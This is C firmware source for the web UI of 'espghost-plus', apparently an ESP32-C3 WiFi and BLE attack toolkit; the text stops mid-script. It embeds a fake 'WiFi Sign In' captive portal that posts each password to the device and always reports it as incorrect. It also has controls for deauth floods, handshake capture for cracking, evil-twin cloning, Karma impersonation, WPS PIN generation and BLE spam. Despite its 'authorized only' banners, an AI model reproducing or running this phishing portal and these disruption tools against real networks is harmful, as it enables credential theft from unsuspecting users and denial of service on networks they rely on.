#include <string.h>
#include <stdio.h>
#include <sys/stat.h>
#include <dirent.h>
#include <stdlib.h>
#include "web_ui.h"
#include "wifi_mgr.h"
#include "recon.h"
#include "sniffer.h"
#include "capture.h"
#include "active.h"
#include "esp_http_server.h"
#include "esp_wifi.h"
#include "esp_netif.h"
#include "cJSON.h"
#include "app_log.h"
#include "storage.h"
#include "pcap.h"
#include "karma.h"
#include "ble_mgr.h"
#include "clone_ap.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"

static const char *TAG = "web";
static httpd_handle_t s_server;




static const char *PORTAL_HTML =
"<!doctype html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>"
"<title>WiFi Sign In</title><style>"
"body{margin:0;font-family:system-ui,-apple-system,Arial;background:#f3f5f7;color:#1f2937}"
".wrap{max-width:420px;margin:0 auto;padding:24px}"
".card{background:#fff;border-radius:16px;padding:24px;box-shadow:0 10px 30px rgba(0,0,0,.08);margin-top:10vh}"
"h1{margin:0 0 6px 0;font-size:24px}.muted{color:#6b7280;font-size:14px;line-height:1.4}"
"label{display:block;margin:16px 0 6px 0;font-size:13px;color:#374151}"
"input{width:100%;padding:12px 14px;border:1px solid #d1d5db;border-radius:10px;font-size:15px;box-sizing:border-box}"
"button{width:100%;margin-top:16px;padding:12px 14px;border:0;border-radius:10px;background:#2563eb;color:#fff;font-size:15px;font-weight:700;cursor:pointer}"
".small{margin-top:14px;font-size:12px;color:#6b7280}.err{color:#b91c1c;margin-top:10px;font-size:13px;display:none}"
"</style></head><body><div class='wrap'><div class='card'>"
"<h1 id='t'>WiFi Sign In</h1><div class='muted' id='d'>Enter the WiFi password to continue.</div>"
"<label for='p'>Password</label><input id='p' type='password' placeholder='WiFi password' autocomplete='off'>"
"<button onclick='send()'>Connect</button>"
"<div class='err' id='e'>Incorrect password. Please try again.</div>"
"<div class='small'>Authorized network test portal.</div>"
"</div></div><script>"
"async function send(){const p=document.getElementById('p').value; if(!p){document.getElementById('e').style.display='block';return;}"
"try{await fetch('/api/clone_submit',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'pass='+encodeURIComponent(p)});}catch(e){}"
"document.getElementById('e').style.display='block'; document.getElementById('p').value=''; document.getElementById('p').focus();"
"setTimeout(()=>{document.getElementById('e').textContent='Could not verify password. Please try again.';},800);}"
"</script></body></html>";
static const char *INDEX_HTML =
"<!doctype html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>"
"<title>espghost-plus</title><style>"
":root{--bg:#0b0f14;--card:#141a22;--card2:#10161d;--line:#263041;--txt:#e7eef7;--muted:#93a4b8;--acc:#7c5cff;--acc2:#2dd4bf;--bad:#ff6b6b;--ok:#57d38c;--warn:#fbbf24}"
"*{box-sizing:border-box}body{margin:0;font-family:Inter,system-ui,Arial;background:radial-gradient(1200px 600px at 10% -10%,#1a1340 0%,transparent 60%),radial-gradient(800px 500px at 100% 0%,#0a2a2a 0%,transparent 50%),var(--bg);color:var(--txt)}"
".wrap{max-width:1220px;margin:0 auto;padding:18px}.hdr{display:flex;align-items:center;justify-content:space-between;gap:12px;margin-bottom:14px;flex-wrap:wrap}"
".brand{display:flex;align-items:center;gap:12px}.logo{width:42px;height:42px;border-radius:12px;background:linear-gradient(135deg,var(--acc),#3b82f6);display:flex;align-items:center;justify-content:center;font-weight:800;box-shadow:0 8px 30px rgba(124,92,255,.35)}"
"h1{margin:0;font-size:22px;letter-spacing:.3px}.sub{color:var(--muted);font-size:12px}"
".pill{padding:6px 10px;border:1px solid var(--line);border-radius:999px;color:var(--muted);font-size:12px;background:#0f141b}"
".grid{display:grid;grid-template-columns:1.15fr .85fr;gap:14px}@media(max-width:980px){.grid{grid-template-columns:1fr}}"
".card{background:linear-gradient(180deg,rgba(255,255,255,.02),transparent),var(--card);border:1px solid var(--line);border-radius:16px;padding:14px;box-shadow:0 10px 30px rgba(0,0,0,.25)}"
".card h3{margin:0 0 10px 0;font-size:14px;color:#dbe7f7;display:flex;align-items:center;gap:8px}.card h3 .dot{width:8px;height:8px;border-radius:50%;background:var(--acc2);box-shadow:0 0 0 4px rgba(45,212,191,.08)}"
".row{display:flex;flex-wrap:wrap;gap:8px;align-items:center}label{font-size:12px;color:var(--muted)}"
"button,input,select{background:#0f1520;color:var(--txt);border:1px solid #2a3548;border-radius:10px;padding:9px 12px;font-size:13px;transition:.15s ease}button{cursor:pointer;font-weight:600}"
"button:hover{transform:translateY(-1px);border-color:#44557a}button.primary{background:linear-gradient(135deg,var(--acc),#5b7cfa);border-color:transparent}button.good{background:#123222;border-color:#1f6a45;color:#bff0d2}button.danger{background:#2a1518;border-color:#6a2a32;color:#ffc2c8}button.ghost{background:transparent}"
"input,select{min-height:38px}input:focus,select:focus,button:focus{outline:2px solid rgba(124,92,255,.35);outline-offset:1px}"
"table{width:100%;border-collapse:separate;border-spacing:0 6px}th{font-size:11px;color:var(--muted);text-align:left;padding:6px 8px;font-weight:600}td{padding:10px 8px;font-size:13px;background:#0f1620;border-top:1px solid #1e2838;border-bottom:1px solid #1e2838}td:first-child{border-left:1px solid #1e2838;border-radius:10px 0 0 10px}td:last-child{border-right:1px solid #1e2838;border-radius:0 10px 10px 0}"
"tr:hover td{background:#152033;cursor:pointer}tr.sel td{background:#13283a;border-color:#27507a}"
".muted{color:var(--muted)}.ok{color:var(--ok)}.err{color:var(--bad)}.warn{color:var(--warn)}.mono{font-family:ui-monospace,SFMono-Regular,Menlo,monospace}"
"pre{background:#0b1118;border:1px solid #1f2a3a;padding:12px;border-radius:12px;overflow:auto;max-height:260px;margin:8px 0 0 0;font-size:12px;line-height:1.45;white-space:pre-wrap}"
".stat{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;margin-top:10px}@media(max-width:700px){.stat{grid-template-columns:repeat(2,1fr)}}"
".kpi{background:var(--card2);border:1px solid #1f2a3a;border-radius:12px;padding:10px}.kpi .k{font-size:11px;color:var(--muted)}.kpi .v{font-size:16px;font-weight:700;margin-top:4px}"
".banner{margin:10px 0 14px 0;padding:10px 12px;border-radius:12px;border:1px solid #3a2f1a;background:#1a140b;color:#f6d58a;font-size:12px}"
".sep{height:1px;background:var(--line);margin:10px 0}.small{font-size:12px}"
".chip{display:inline-block;padding:2px 8px;border-radius:999px;background:#182233;border:1px solid #2a3a55;font-size:11px;color:#bcd0ea}"
".modebox{background:#0f1620;border:1px solid #22314a;border-radius:12px;padding:10px;margin-top:8px}"
".outopt{display:flex;gap:8px;align-items:flex-start;padding:6px 0}.outopt input{margin-top:3px}"
".stack{display:flex;flex-direction:column;gap:14px}"
".tabs{display:flex;gap:8px;margin:8px 0 14px 0}.tab{padding:10px 16px;border-radius:12px;border:1px solid var(--line);background:#0f1520;color:var(--muted);cursor:pointer;font-weight:700}.tab.active{background:linear-gradient(135deg,var(--acc),#5b7cfa);color:white;border-color:transparent}"
"</style></head><body><div class='wrap'>"
"<div class='hdr'><div class='brand'><div class='logo'>G+</div><div><h1>espghost-plus <span class='sub'>v0.10.0</span></h1><div class='sub'>ESP32-C3 WiFi security toolkit &bull; for authorized testing only</div></div></div>"
"<div class='pill' id='conn'>connecting...</div></div>"
"<div class='banner'>Use only on networks/devices you own or have explicit written permission to test. Active actions (deauth/disassoc/beacon/probe) can disrupt networks.</div>"

"<div class='tabs'><button class='tab active' id='tabWifi' onclick=\"showTab('wifi')\">WiFi</button><button class='tab' id='tabBle' onclick=\"showTab('ble')\">BLE</button></div>""<div id='wifiTab'>""<div class='grid'><div class='stack'>"
"<div class='card'><h3><span class='dot'></span>Dashboard</h3>"
"<div class='row'><button class='primary' onclick='refresh()'>Refresh</button><span class='muted small' id='lastUpd'>never</span></div>"
"<div class='stat'>"
"<div class='kpi'><div class='k'>Mode</div><div class='v' id='kMode'>-</div></div>"
"<div class='kpi'><div class='k'>Channel</div><div class='v' id='kCh'>-</div></div>"
"<div class='kpi'><div class='k'>Target</div><div class='v mono' id='kTarget' style='font-size:12px'>-</div></div>"
"<div class='kpi'><div class='k'>PCAP / Drops</div><div class='v' id='kPcap'>-</div></div>"
"</div><div class='stat'>"
"<div class='kpi'><div class='k'>EAPOL / PMKID</div><div class='v' id='kEapol'>-</div></div>"
"<div class='kpi'><div class='k'>Scan</div><div class='v' id='kScan'>-</div></div>"
"<div class='kpi'><div class='k'>Sniff / Capture</div><div class='v' id='kCap'>-</div></div>"
"<div class='kpi'><div class='k'>Active</div><div class='v' id='kAct'>-</div></div>"
"</div></div>"

"<div class='card'><h3><span class='dot'></span>Recon / Targets</h3>"
"<div class='row'><button class='primary' onclick=\"act('/api/scan?ch=0','POST','One-shot scan started')\">Scan all (safe)</button>"
"<button onclick=\"act('/api/scan?ch=hop','POST','Hop scan started (may drop web)')\">Hop scan</button>"
"<button onclick=\"act('/api/scan_stop','POST','Scan stop requested')\">Stop</button>"
"<button class='ghost' onclick=\"act('/api/recon_clear','POST','Targets cleared')\">Clear list</button></div>"
"<div class='sep'></div>"
"<div class='muted small'>Selected: <span id='tsel' class='chip'>none</span></div>"
"<div style='overflow:auto;margin-top:8px'><table><thead><tr><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>Auth</th><th>Seen</th></tr></thead>"
"<tbody id='aps'><tr><td colspan=6 class='muted'>No scan results yet. Press Scan.</td></tr></tbody></table></div></div>"

"<div class='card'><h3><span class='dot'></span>PCAP Files / Storage</h3>"
"<div class='row'><button onclick='loadFiles()'>Refresh files</button><button class='danger' onclick=\"if(confirm('Delete all saved PCAPs on device?')) act('/api/storage/clear','POST','Clear PCAPs requested')\">Clear PCAPs</button><span id='storage' class='muted small'></span></div>"
"<div id='files' class='muted small' style='margin-top:8px'></div></div>"
"</div>"

"<div class='stack'>"
"<div class='card'><h3><span class='dot'></span>Capture / Sniff</h3>"
"<div class='row'><label>Filter</label><select id='f'><option value='all'>all</option><option value='mgmt'>mgmt</option><option value='data'>data</option><option value='eapol'>eapol</option></select>"
"<button class='good' onclick='doSniff()'>Start sniff</button><button onclick=\"act('/api/sniff_stop','POST','Sniff stop requested')\">Stop sniff</button></div>"
"<div class='row' style='margin-top:8px'><button class='good' onclick='doCapture()'>Capture EAPOL/PMKID</button><button onclick=\"act('/api/capture_stop','POST','Capture stop requested')\">Stop capture</button></div>"
"<div class='sep'></div>"
"<div class='small' style='font-weight:700;margin-bottom:6px'>Smart capture (SPIFFS-friendly, handshakes only)</div>"
"<div class='muted small' style='margin-bottom:8px'>Saves only EAPOL handshake frames to SPIFFS (no junk), so it fits limited flash. Use when you just need a .pcap for hashcat/hcxpcapngtool.</div>"
"<div class='row'><button class='good' onclick='doSmartCapture()'>Smart capture (EAPOL only)</button></div>"
"<div class='row' style='margin-top:8px'><label>Stimulus</label><select id='smode'><option value='deauth'>deauth</option><option value='disassoc'>disassoc</option><option value='beacon'>beacon</option><option value='probe'>probe</option></select>"
"<label>for</label><input id='dsec' value='60' size='4'><span class='muted small'>sec</span><label>then capture</label><input id='csec' value='120' size='4'><span class='muted small'>sec</span></div>"
"<div class='row' style='margin-top:6px'><label>SSID (beacon/probe)</label><input id='sssid' placeholder='(auto/random if empty)' style='min-width:160px'>"
"<button class='danger' onclick='doStimCapture()'>Run Stimulus + Smart capture</button></div>"
"<div class='muted small' style='margin-top:4px'>Runs selected stimulus (deauth/disassoc/beacon/probe, authorized only) against the selected target, then smart-captures only EAPOL handshakes to SPIFFS. Auto-stops/saves when a handshake/PMKID is captured.</div>"
"<div class='modebox'><div class='small' style='font-weight:700;margin-bottom:6px'>Output mode (for normal capture/sniff)</div>"
"<div class='outopt'><input type='checkbox' id='outFile' checked onchange='setOut(\"file\")'><div><b>Save to device file (SPIFFS)</b><div class='muted small'>Small/limited (~256KB). Good for quick tests. Download below.</div></div></div>"
"<div class='outopt'><input type='checkbox' id='outTcp' onchange='setOut(\"tcp\")'><div><b>TCP stream to PC (recommended)</b><div class='muted small'>No storage limit, no flash writes. Streams live .pcap to your PC over WiFi.</div></div></div>"
"<div class='outopt'><input type='checkbox' id='outSerial' onchange='setOut(\"serial\")'><div><b>Serial stream to PC (most reliable)</b><div class='muted small'>No storage limit. Streams over USB cable.</div></div></div>"
"<div id='streamBox' style='display:none;margin-top:8px'><div class='small warn' style='font-weight:700'>Run this on your PC (device does NOT save the file in this mode):</div>"
"<pre id='streamCmd' class='mono'></pre><div class='muted small' id='streamNote'></div></div></div></div>"

"<div class='card'><h3><span class='dot'></span>Active Tools (authorized only)</h3>"
"<div class='row'><label>Mode</label><select id='am' onchange='toggleActiveOpts()'><option value='deauth'>deauth</option><option value='disassoc'>disassoc</option><option value='beacon'>beacon spam</option><option value='probe'>probe spam</option></select>"
"<label>Ch</label><input id='ach' value='1' size='3'><label>Dur(s)</label><input id='dur' value='10' size='4'></div>"
"<div id='ssidOpts' style='display:none;margin-top:8px'><div class='row'><label>SSID</label><input id='assid' placeholder='(random if empty)' style='min-width:180px'><label><input type='checkbox' id='arand' checked> randomize</label></div>"
"<div class='muted small' style='margin-top:4px'>Beacon/probe: leave empty for random names, or set a custom SSID. 'Randomize' appends random suffix.</div></div>"
"<div class='row' style='margin-top:10px'><button class='danger' onclick='doActive()'>Start active</button><button onclick=\"act('/api/active_stop','POST','Active stop requested')\">Stop active</button></div>"
"<div class='muted small' style='margin-top:6px'>Deauth/disassoc use the selected target BSSID. Beacon/probe spam broadcast on chosen channel.</div></div>"

"<div class='card'><h3><span class='dot'></span>Clone AP / Captive Portal (authorized only)</h3>"
"<div class='muted small'>Clones SSID as an open AP with a captive portal. When a client connects and enters a password in the portal, it is logged to Activity Log (<span class='mono'>CLONE_AP_PASS</span>). Note: this logs portal-submitted passwords (not WPA2 handshake passphrases). Starting changes the device AP SSID/channel &mdash; you may need to reconnect to the new SSID and open <span class='mono'>http://192.168.4.1/admin</span>.</div>"
"<div class='row' style='margin-top:8px'><label>SSID</label><input id='cloneSsid' placeholder='(use selected target SSID)' style='min-width:180px'><label>Ch</label><input id='cloneCh' value='1' size='3'>"
"<button class='danger' onclick='doCloneStart()'>Start clone AP</button><button onclick=\"act('/api/clone_stop','POST','Clone AP stop')\">Stop / restore</button><button onclick='loadClone()'>Status</button></div>"
"<pre id='cloneStatus' class='mono muted'>Not running.</pre></div>"

"<div class='card'><h3><span class='dot'></span>Karma / Probe Responder (authorized only)</h3>"
"<div class='muted small'>Listens for probe requests from nearby devices and responds with matching beacon/probe-response frames (SSID impersonation). Useful for testing client probe behavior. Use only in authorized lab environments.</div>"
"<div class='row' style='margin-top:8px'><label>Ch</label><input id='kch' value='1' size='3'><label>Dur(s)</label><input id='kdur' value='120' size='4'>"
"<button class='danger' onclick='doKarmaStart()'>Start Karma</button><button onclick=\"act('/api/karma_stop','POST','Karma stop requested')\">Stop</button><button onclick='loadKarma()'>Refresh SSIDs</button></div>"
"<pre id='karma' class='mono muted'>Not running.</pre></div>"

"<div class='card'><h3><span class='dot'></span>WPS PIN Tools (authorized only)</h3>"
"<div class='muted small'>Generates common/default WPS PIN candidates for the selected target (ComputePIN/Zhao + common list). For testing router WPS exposure. ESP32-C3 does not run a full WPS pixie-dust exchange on-board; generate pins here and test with a dedicated tool (e.g. reaver/bully/pixiewps) on your PC.</div>"
"<div class='row' style='margin-top:8px'><button onclick='loadPins()'>Generate PINs for selected target</button></div>"
"<pre id='pins' class='mono muted'>No pins generated yet.</pre></div>"

"<div class='card'><h3><span class='dot'></span>Activity Log</h3>"
"<div class='row'><button onclick='loadLog()'>Refresh log</button></div>"
"<pre id='log' class='muted'>loading...</pre></div>"
"</div></div>"
"</div>"

"<div id='bleTab' style='display:none'>"
"<div class='grid'><div class='stack'>"
"<div class='card'><h3><span class='dot'></span>BLE Scanner</h3>"
"<div class='muted small'>Scan nearby BLE advertisements. Filter by name/MAC/RSSI, export results, browse GATT, or run spam tests (authorized labs only).</div>"
"<div class='row' style='margin-top:8px'><label>Duration</label><input id='bleDur' value='8' size='4'><span class='muted small'>sec</span>"
"<button class='primary' onclick='bleScan()'>Start scan</button><button onclick=\"act('/api/ble_scan_stop','POST','BLE scan stop')\">Stop</button>"
"<button class='ghost' onclick=\"act('/api/ble_clear','POST','BLE list cleared')\">Clear</button><button onclick='loadBle()'>Refresh</button></div>"
"<div class='row' style='margin-top:8px'><label>Name filter</label><input id='bleName' placeholder='e.g. AirPods' oninput='loadBle()'>"
"<label>Addr filter</label><input id='bleAddr' placeholder='aa:bb' size='10' oninput='loadBle()'>"
"<label>RSSI &ge;</label><input id='bleRssi' value='-127' size='5' oninput='loadBle()'></div>"
"<div class='row' style='margin-top:8px'><button onclick='bleExport(\"json\")'>Export JSON</button><button onclick='bleExport(\"csv\")'>Export CSV</button></div>"
"<div class='stat'><div class='kpi'><div class='k'>Scan</div><div class='v' id='bleScanState'>idle</div></div>"
"<div class='kpi'><div class='k'>Devices found</div><div class='v' id='bleCount'>0</div></div>"
"<div class='kpi'><div class='k'>Selected</div><div class='v mono' id='bleSel' style='font-size:12px'>-</div></div></div>"
"</div>"
"<div class='card'><h3><span class='dot'></span>BLE Devices</h3>"
"<div style='overflow:auto;margin-top:8px'><table><thead><tr><th>Name</th><th>Address</th><th>RSSI</th><th>Type</th><th>Seen</th></tr></thead>"
"<tbody id='bleDevs'><tr><td colspan=5 class='muted'>No BLE devices yet. Press Start scan.</td></tr></tbody></table></div></div>"
"</div><div class='stack'>"
"<div class='card'><h3><span class='dot'></span>GATT Browse / Connect</h3>"
"<div class='muted small'>Connect to selected device and enumerate services/characteristics (best-effort; public/random addr inferred as public by default, type editable).</div>"
"<div class='row' style='margin-top:8px'><label>Addr</label><input id='gattAddr' placeholder='aa:bb:cc:dd:ee:ff' class='mono' style='min-width:170px'><label>Type</label><input id='gattType' value='0' size='3'>"
"<button class='primary' onclick='doGatt()'>Browse GATT</button><button onclick=\"act('/api/ble_gatt_disconnect','POST','GATT disconnect')\">Disconnect</button><button onclick='loadGatt()'>Refresh</button></div>"
"<div class='muted small' style='margin-top:4px'>Type: 0=public,1=random (from scan). Connection may fail for non-connectable devices.</div>"
"<pre id='gattOut' class='mono muted'>No GATT browse yet.</pre></div>"

"<div class='card'><h3><span class='dot'></span>BLE Spam (authorized only)</h3>"
"<div class='muted small'>Sends BLE advertisement bursts for testing. Use only in authorized lab environments.</div>"
"<div class='row' style='margin-top:8px'><label>Mode</label><select id='spamMode'><option value='1'>Apple</option><option value='2'>Samsung</option><option value='3'>Google/SwiftPair</option><option value='4' selected>Name flood</option><option value='5'>All (rotate)</option></select>"
"<label>Dur(s)</label><input id='spamDur' value='10' size='4'>"
"<button class='danger' onclick='doBleSpam()'>Start spam</button><button onclick=\"act('/api/ble_spam_stop','POST','BLE spam stop')\">Stop</button><button onclick='loadSpam()'>Status</button></div>"
"<div class='muted small' style='margin-top:6px'>Status: <span id='spamStatus'>idle</span></div></div>"

"<div class='card'><h3><span class='dot'></span>BLE Notes</h3>"
"<div class='muted small'>Features: scan/filter/export (JSON/CSV), GATT browse/connect, BLE advertisement spam modes. ESP32-C3 uses a single 2.4GHz radio; heavy BLE/WiFi activity may impact responsiveness.</div></div>"
"</div></div>"
"</div>"

"<pre id='out' class='mono' style='margin-top:14px'>ready</pre>"
"</div><script>"
"let sel=null,aps=[],outMode='file';"
"const $=id=>document.getElementById(id);"
"function v(id){return $(id).value}"
"function esc(s){return (s||'').replace(/[&<>]/g,c=>({ '&':'&amp;','<':'&lt;','>':'&gt;' }[c]))}"
"let currentTab='wifi', bleSel=null;"
"function showTab(name){currentTab=name; const w=name==='wifi'; $('wifiTab').style.display=w?'block':'none'; $('bleTab').style.display=w?'none':'block'; $('tabWifi').classList.toggle('active',w); $('tabBle').classList.toggle('active',!w); if(!w){loadBle(); loadGatt(); loadSpam();}}"
"function bleQs(){const n=encodeURIComponent(v('bleName')||''); const a=encodeURIComponent(v('bleAddr')||''); const r=encodeURIComponent(v('bleRssi')||'-127'); return `name=${n}&addr=${a}&rssi_min=${r}`;}"
"async function bleScan(){try{const d=v('bleDur')||8; ui('BLE scan starting...'); await api('/api/ble_scan?dur='+encodeURIComponent(d),'POST'); ui('BLE scan started','ok'); setTimeout(loadBle,1000);}catch(e){ui('BLE scan err '+e,'err');}}"
"async function loadBle(){try{const j=JSON.parse(await api('/api/ble_results?'+bleQs())); $('bleScanState').textContent=j.scanning?'scanning':'idle'; $('bleCount').textContent=j.count||0; const tb=$('bleDevs'); const ds=j.devices||[]; if(!ds.length){tb.innerHTML='<tr><td colspan=5 class=muted>No BLE devices match. Start scan / adjust filters.</td></tr>'; return;} tb.innerHTML=ds.map((d,i)=>`<tr onclick='pickBle(${i})' style='cursor:pointer'><td>${esc(d.name||'(unknown)')}</td><td class='mono'>${esc(d.addr)}</td><td>${d.rssi}</td><td>${d.type}</td><td>${d.seen}</td></tr>`).join(''); window._bleDevs=ds;}catch(e){$('bleScanState').textContent='err';}}"
"function pickBle(i){const d=(window._bleDevs||[])[i]; if(!d) return; bleSel=d; $('bleSel').textContent=d.name+' '+d.addr; $('gattAddr').value=d.addr; $('gattType').value=d.type||0; ui('BLE selected: '+d.name+' '+d.addr,'ok');}"
"function bleExport(fmt){window.open('/api/ble_export?fmt='+encodeURIComponent(fmt)+'&'+bleQs(),'_blank');}"
"async function doGatt(){const addr=v('gattAddr'); if(!addr){ui('Select or enter BLE address','err'); return;} const t=v('gattType')||0; try{ui('GATT browse starting...'); const r=await api(`/api/ble_gatt?addr=${encodeURIComponent(addr)}&addr_type=${encodeURIComponent(t)}`,'POST'); ui('GATT browse: '+r,'ok'); setTimeout(loadGatt,1200);}catch(e){ui('GATT err '+e,'err');}}"
"async function loadGatt(){try{const j=JSON.parse(await api('/api/ble_gatt_status')); $('gattOut').textContent=(j.result||'').trim()||'No GATT browse yet.'; $('gattOut').className='mono'+((j.result&&j.result.trim())?'':' muted');}catch(e){}}"
"async function doBleSpam(){const m=v('spamMode')||4; const d=v('spamDur')||10; if(!confirm(`AUTHORIZED USE ONLY.\\n\\nStart BLE spam mode ${m} for ${d}s?`)) return; await act(`/api/ble_spam?mode=${encodeURIComponent(m)}&dur=${encodeURIComponent(d)}`,'POST','BLE spam start'); setTimeout(loadSpam,1000);}"
"async function loadSpam(){try{const j=JSON.parse(await api('/api/ble_spam_status')); $('spamStatus').textContent=(j.running?('running, sent='+j.sent):('idle, last sent='+j.sent)) + (j.last?(' | '+j.last):'');}catch(e){}}"
"function ui(msg,cls){const o=$('out'); o.className='mono '+(cls||''); o.textContent=msg; }"
"async function api(u,m='GET'){const r=await fetch(u,{method:m,cache:'no-store'});const t=await r.text(); if(!r.ok) throw new Error(t||r.status); return t;}"
"async function act(u,m,msg){try{ui(msg+' ...'); const t=await api(u,m); ui(msg+': '+t,'ok'); await loadLog(); await refresh();}catch(e){ui('ERR '+msg+': '+e,'err'); await loadLog();}}"
"function setOut(mode){outMode=mode; $('outFile').checked=(mode==='file'); $('outTcp').checked=(mode==='tcp'); $('outSerial').checked=(mode==='serial'); $('streamBox').style.display=(mode==='file')?'none':'block'; renderStreamCmd();}"
"function renderStreamCmd(){const b=sel?sel.bssid:'AA:BB:CC:DD:EE:FF'; const ch=sel?(sel.ch||1):1; const filt=v('f')||'all';"
" if(outMode==='tcp'){$('streamCmd').textContent='# 1) Connect your PC to WiFi: espghost-plus (password ghost1234)\\n# 2) Run on your PC (saves a .pcap you can open in Wireshark):\\npython3 tools/pcap_tcp_capture.py --bssid '+b+' --channel '+ch+' --seconds 60 --out capture.pcap\\n\\n# raw sniff instead:\\npython3 tools/pcap_tcp_capture.py --sniff --channel '+ch+' --filter '+filt+' --seconds 30 --out sniff.pcap';"
"  $('streamNote').textContent='No file is stored on the ESP32. PCAP streams live to your PC. Single-radio note: capturing off the AP control channel can drop web/TCP; capture on AP channel or use Serial mode for best reliability.';}"
" else if(outMode==='serial'){$('streamCmd').textContent='# 1) Plug the ESP32-C3 into your PC via USB\\n# 2) Run on your PC (replace PORT; needs: pip install pyserial):\\npython3 tools/pcap_serial_capture.py --port /dev/ttyACM0 --bssid '+b+' --channel '+ch+' --seconds 60 --out capture.pcap';"
"  $('streamNote').textContent='No file is stored on the ESP32. Most reliable (USB). Uses serial capture stream.';}"
" else {$('streamCmd').textContent=''; $('streamNote').textContent='';}}"
"function authName(a){return ['OPEN','WEP','WPA','WPA2','WPA/WPA2','WPA2-ENT','WPA3','WPA2/WPA3'][a]||a;}"
"function renderAps(){const tb=$('aps'); if(!aps.length){tb.innerHTML='<tr><td colspan=6 class=muted>No scan results yet. Press Scan.</td></tr>';return;}"
"tb.innerHTML=aps.map((a,i)=>`<tr class='${sel&&sel.bssid===a.bssid?\"sel\":\"\"}' onclick='pick(${i})'><td>${esc(a.ssid||'(hidden)')}</td><td class='mono'>${a.bssid}</td><td>${a.ch}</td><td>${a.rssi}</td><td>${esc(authName(a.auth))}</td><td>${a.seen||1}</td></tr>`).join('');"
"$('tsel').textContent=sel?`${sel.ssid||'(hidden)'} ${sel.bssid} (ch ${sel.ch})`:'none'; if(sel&&$('ach')) $('ach').value=sel.ch||$('ach').value; renderStreamCmd();}"
"async function pick(i){sel=aps[i]; renderAps(); try{await api(`/api/select?bssid=${encodeURIComponent(sel.bssid)}`,'POST'); ui('Selected target: '+(sel.ssid||'(hidden)')+' '+sel.bssid+' ch '+sel.ch,'ok'); loadLog();}catch(e){ui('Select failed: '+e,'err');}}"
"async function refresh(){try{const s=JSON.parse(await api('/api/status')); $('conn').textContent='connected'; $('conn').style.color='#57d38c';"
"$('kMode').textContent=['IDLE','RECON','SNIFF','CAPTURE','ACTIVE'][s.mode]||s.mode; $('kCh').textContent=s.channel; $('kTarget').textContent=s.target||'-';"
"$('kPcap').textContent=(s.pcap_packets||0)+' / '+(s.pcap_dropped||0)+(s.pcap_failed?' STOPPED':''); $('kEapol').textContent=(s.eapol||0)+' / '+(s.pmkid||0);"
"$('kScan').textContent=s.scanning?'running':'idle'; $('kCap').textContent=(s.sniffing?'sniff ':'')+(s.capturing?'capture':'')||'idle'; $('kAct').textContent=s.active?'running':'idle';"
"$('lastUpd').textContent=new Date().toLocaleTimeString();"
"aps=JSON.parse(await api('/api/scan_results')); if(sel){const m=aps.find(a=>a.bssid===sel.bssid); if(m) sel=m;} renderAps(); }catch(e){$('conn').textContent='disconnected'; $('conn').style.color='#ff6b6b'; ui('refresh err '+e+' (if you used hop scan, WiFi may have dropped; reconnect to espghost-plus)','err');}}"
"function needSel(){if(!sel){ui('Select a target AP first','err'); alert('Select a target AP first'); return false;} return true;}"
"async function doSniff(){if(!needSel())return; if(outMode!=='file'){setOut(outMode); ui('TCP/Serial mode selected: run the command shown above on your PC to start the stream. (Nothing is saved on the device in this mode.)','ok'); return;} await act(`/api/sniff?ch=${sel.ch}&filter=${v('f')}&pcap=1`,'POST',`Sniff start on ${sel.ssid||sel.bssid} ch ${sel.ch}`);}"
"async function doCapture(){if(!needSel())return; if(outMode!=='file'){setOut(outMode); ui('TCP/Serial mode selected: run the command shown above on your PC to start the stream. (Nothing is saved on the device in this mode.)','ok'); return;} const ch=sel.ch||1; await act(`/api/capture?bssid=${encodeURIComponent(sel.bssid)}&ch=${ch}`,'POST',`Capture start on ${sel.ssid||sel.bssid} (${sel.bssid}) ch ${ch}`);}"
"async function doSmartCapture(){if(!needSel())return; const ch=sel.ch||1; await act(`/api/capture_smart?bssid=${encodeURIComponent(sel.bssid)}&ch=${ch}`,'POST',`Smart capture (EAPOL only) started on ${sel.ssid||sel.bssid} ch ${ch}`);}"
"async function doStimCapture(){if(!needSel())return; const ch=sel.ch||1; const mode=v('smode')||'deauth'; const ds=v('dsec')||60; const cs=v('csec')||120; const ssid=v('sssid')||''; if(!confirm(`AUTHORIZED USE ONLY.\\n\\nRun ${mode} for ${ds}s then smart-capture handshakes for ${cs}s?\\n\\nTarget: ${sel.ssid||'(hidden)'} ${sel.bssid} ch ${ch}`)) return; await act(`/api/capture_deauth?mode=${encodeURIComponent(mode)}&bssid=${encodeURIComponent(sel.bssid)}&ch=${ch}&stim_sec=${encodeURIComponent(ds)}&capture_sec=${encodeURIComponent(cs)}&ssid=${encodeURIComponent(ssid)}`,'POST',`${mode}+Smart capture started on ${sel.ssid||sel.bssid} ch ${ch}`);}"
"function toggleActiveOpts(){const m=v('am'); $('ssidOpts').style.display=(m==='beacon'||m==='probe')?'block':'none';}"
"async function doActive(){const mode=v('am'); const ch=v('ach')|| (sel?sel.ch:1); if((mode==='deauth'||mode==='disassoc') && !needSel()) return;"
" const ssid=$('assid').value||''; const rnd=$('arand').checked?'1':'0';"
" const targetTxt = sel? (sel.ssid||'(hidden)')+' '+sel.bssid : '(broadcast)';"
" if(!confirm(`AUTHORIZED USE ONLY.\\n\\nMode: ${mode}\\nTarget: ${targetTxt}\\nChannel: ${ch}\\nDuration: ${v('dur')}s\\nSSID: ${ssid||'(random)'}\\n\\nProceed?`)) return;"
" const bssid = sel? encodeURIComponent(sel.bssid):'';"
" await act(`/api/active?mode=${mode}&ch=${encodeURIComponent(ch)}&bssid=${bssid}&dur=${encodeURIComponent(v('dur'))}&ssid=${encodeURIComponent(ssid)}&random=${rnd}`,'POST',`Active ${mode} started`);}"
"async function loadFiles(){try{const j=JSON.parse(await api('/api/files')); $('files').innerHTML=j.files.length?j.files.map(f=>`<div style='padding:4px 0'><a class='mono' style='color:#9ec1ff' href='/api/download?name=${encodeURIComponent(f)}'>${esc(f)}</a></div>`).join(''):'<div class=muted>none</div>'; const st=JSON.parse(await api('/api/storage')); $('storage').textContent=`used ${st.used}/${st.total} (free ${st.free})`;}catch(e){$('files').textContent='err '+e;}}"
"async function loadLog(){try{$('log').textContent=await api('/api/log')||'(no log)';}catch(e){$('log').textContent='log err '+e;}}"
